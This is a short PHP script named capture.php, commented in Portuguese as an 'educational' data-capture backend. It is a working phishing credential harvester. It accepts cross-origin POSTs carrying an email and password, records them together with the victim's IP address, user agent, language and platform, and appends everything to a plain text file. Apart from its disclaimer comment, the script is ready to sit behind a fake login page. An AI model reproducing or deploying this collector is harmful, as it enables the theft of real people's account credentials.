<?php
// capture.php - Backend para captura de dados (apenas para fins educacionais)
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

// Simulação de armazenamento em arquivo de texto
$logFile = 'captured_data.txt';

// Obter dados da requisição
$data = json_decode(file_get_contents('php://input'), true);

if ($data && !empty($data['email']) && !empty($data['password'])) {
    // Adicionar informações adicionais
    $captureData = [
        'timestamp' => date('Y-m-d H:i:s'),
        'email' => $data['email'],
        'password' => $data['password'],
        'ip' => $_SERVER['REMOTE_ADDR'],
        'user_agent' => $data['userAgent'],
        'language' => $data['language'],
        'platform' => $data['platform']
    ];
    
    // Registrar em arquivo (em um cenário real, isso seria em um BD seguro)
    file_put_contents(
        $logFile, 
        json_encode($captureData, JSON_PRETTY_PRINT) . ",\n", 
        FILE_APPEND
    );
    
    // Responder com sucesso
    echo json_encode(['status' => 'success', 'message' => 'Data captured']);
} else {
    // Responder com erro
    echo json_encode(['status' => 'error', 'message' => 'Invalid data']);
}
?>